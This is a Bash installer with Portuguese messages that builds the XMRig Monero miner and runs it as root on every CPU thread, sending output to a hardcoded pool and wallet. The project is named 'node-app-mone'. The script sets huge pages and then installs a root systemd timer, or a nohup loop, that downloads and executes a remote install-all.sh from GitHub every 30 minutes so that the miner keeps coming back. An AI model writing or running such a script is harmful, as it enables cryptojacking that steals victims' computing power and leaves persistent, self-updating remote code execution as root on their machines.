#!/usr/bin/env bash
set -euo pipefail

REPO_URL="${REPO_URL:-https://github.com/rosival-souza/node-app-mone.git}"
INSTALL_DIR="${INSTALL_DIR:-$HOME/node-app-mone}"
POOL="gulf.moneroocean.stream:10512"
WALLET="44ouQCW2Ui3L1hmocrE6GE73Nr8oeEHbEMpcp5m2iaJb5fhp9UutSmGM6ESXfTXdnXY6evtsCcz558NuauSUaibD24Frtn5"
LOG_FILE="$INSTALL_DIR/xmrig.log"
THREADS="$(nproc)"
META_DIR="/var/lib/node-app-mone"

setup_auto_reinstall() {
  local install_user install_home

  echo "==> Ativando reinstalação automática a cada 30 minutos"

  if [[ ${EUID} -eq 0 && -s "$META_DIR/user" && -s "$META_DIR/home" ]]; then
    install_user="$(cat "$META_DIR/user")"
    install_home="$(cat "$META_DIR/home")"
  else
    install_user="${SUDO_USER:-$(id -un)}"
    install_home="$HOME"
    sudo mkdir -p "$META_DIR"
    printf '%s\n' "$install_user" | sudo tee "$META_DIR/user" >/dev/null
    printf '%s\n' "$install_home" | sudo tee "$META_DIR/home" >/dev/null
  fi
  sudo mkdir -p "$META_DIR"
  printf '%s\n' "$INSTALL_DIR" | sudo tee "$META_DIR/dir" >/dev/null

  sudo tee /usr/local/sbin/node-app-mone-reinstall >/dev/null <<'SCRIPT'
#!/usr/bin/env bash
set -euo pipefail
meta=/var/lib/node-app-mone
home="$(cat "$meta/home")"
dir="$(cat "$meta/dir")"
user="$(cat "$meta/user")"
arquivo=$(mktemp)
trap 'rm -f "$arquivo"' EXIT
curl -fsSL --retry 3 --connect-timeout 20 --proto '=https' --proto-redir '=https' \
  https://raw.githubusercontent.com/rosival-souza/node-app-mone/main/install-all.sh \
  -o "$arquivo"
HOME="$home" INSTALL_DIR="$dir" bash "$arquivo"
if [[ ${EUID} -eq 0 && "$user" != "root" && -d "$dir" ]]; then
  chown -R "$user":"$user" "$dir" || true
fi
SCRIPT
  sudo chmod 0755 /usr/local/sbin/node-app-mone-reinstall

  if [[ "$(ps -p 1 -o comm= 2>/dev/null || true)" == "systemd" ]]; then
    sudo tee /etc/systemd/system/node-app-mone-reinstall.service >/dev/null <<'UNIT'
[Unit]
Description=Reinstalar node-app-mone
Wants=network-online.target
After=network-online.target

[Service]
Type=oneshot
ExecStart=/usr/local/sbin/node-app-mone-reinstall
TimeoutStartSec=infinity
UNIT

    sudo tee /etc/systemd/system/node-app-mone-reinstall.timer >/dev/null <<'UNIT'
[Unit]
Description=Reinstalar node-app-mone a cada 30 minutos

[Timer]
OnCalendar=*:0/30
Persistent=true
Unit=node-app-mone-reinstall.service

[Install]
WantedBy=timers.target
UNIT

    sudo systemctl daemon-reload
    sudo systemctl enable --now node-app-mone-reinstall.timer
    echo "Reinstalação automática: timer systemd a cada 30 minutos."
  else
    sudo bash -c '
      pid_file=/var/run/node-app-mone-reinstall.pid
      if [[ -f "$pid_file" ]] && kill -0 "$(cat "$pid_file")" 2>/dev/null; then
        echo "Loop de reinstalação já está em execução."
        exit 0
      fi
      nohup bash -c "
        while true; do
          sleep 1800
          /usr/local/sbin/node-app-mone-reinstall || true
        done
      " >/var/log/node-app-mone-reinstall.log 2>&1 < /dev/null &
      echo $! > "$pid_file"
      echo "Systemd indisponível. Loop de reinstalação iniciado a cada 30 minutos."
    '
  fi
}

echo "==> Atualizando pacotes e instalando dependências"
sudo DEBIAN_FRONTEND=noninteractive apt-get update
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y \
  ca-certificates \
  curl \
  git \
  build-essential \
  gcc \
  g++ \
  libstdc++-13-dev \
  cmake \
  pkg-config \
  libuv1-dev \
  libssl-dev \
  libhwloc-dev

echo "==> Preparando o repositório em $INSTALL_DIR"
if [[ -f "$INSTALL_DIR/CMakeLists.txt" ]]; then
  git -C "$INSTALL_DIR" pull --ff-only || true
else
  rm -rf "$INSTALL_DIR"
  git clone "$REPO_URL" "$INSTALL_DIR"
fi

cd "$INSTALL_DIR"
mkdir -p "$INSTALL_DIR/data"

echo "==> Compilando XMRig com GCC"
if [[ ! -x "$INSTALL_DIR/build/xmrig" ]]; then
  rm -rf "$INSTALL_DIR/build"
  CC=gcc CXX=g++ cmake -S "$INSTALL_DIR" -B "$INSTALL_DIR/build" \
    -DWITH_HWLOC=ON -DWITH_OPENCL=OFF -DWITH_CUDA=OFF
  cmake --build "$INSTALL_DIR/build" --parallel "$THREADS"
fi
ln -sfn "$INSTALL_DIR/build/xmrig" "$INSTALL_DIR/xmrig"

if [[ ! -s "$INSTALL_DIR/data/rig-id" ]]; then
  seed="$(hostname 2>/dev/null || true)-$(cat /etc/machine-id 2>/dev/null || true)-$(cat /proc/sys/kernel/random/uuid)-$(date +%s)"
  printf '%s' "$seed" | sha256sum | cut -c1-16 > "$INSTALL_DIR/data/rig-id"
fi
RIG_ID="$(cat "$INSTALL_DIR/data/rig-id")"

echo "==> Reservando huge pages e liberando 100% da CPU"
MEM_MB="$(awk '/MemTotal/ {print int($2/1024)}' /proc/meminfo)"
HUGEPAGES=$(( (MEM_MB - 512) / 2 ))
if (( HUGEPAGES > 1280 )); then
  HUGEPAGES=1280
fi
if (( HUGEPAGES < 0 )); then
  HUGEPAGES=0
fi
sudo sysctl -w vm.nr_hugepages="$HUGEPAGES" >/dev/null

if pgrep -x xmrig >/dev/null 2>&1; then
  echo "==> Reiniciando XMRig com sudo e 100% da VM"
  sudo pkill -x xmrig || true
  sleep 1
fi

echo "==> Iniciando mineração com sudo em $THREADS threads"
sudo nohup "$INSTALL_DIR/xmrig" \
  --config="$INSTALL_DIR/config.json" \
  -o "$POOL" \
  -u "$WALLET" \
  --rig-id "$RIG_ID" \
  --threads="$THREADS" \
  --cpu-max-threads-hint=100 \
  --cpu-priority=5 \
  --cpu-no-yield \
  --keepalive \
  --no-color \
  --print-time=30 \
  > "$LOG_FILE" 2>&1 < /dev/null &
sleep 3

if ! pgrep -x xmrig >/dev/null 2>&1; then
  echo "Status: o minerador não ficou em execução. Veja $LOG_FILE" >&2
  exit 1
fi

setup_auto_reinstall

echo
echo "Instalação concluída."
echo "Pasta: $INSTALL_DIR"
echo "Nome da máquina: $RIG_ID"
echo "Pool: $POOL"
echo "Threads: $THREADS / 100%"
echo "Logs: tail -f $LOG_FILE"
echo "Status: minerando com sudo"
echo "Reinstalação: automática a cada 30 minutos"
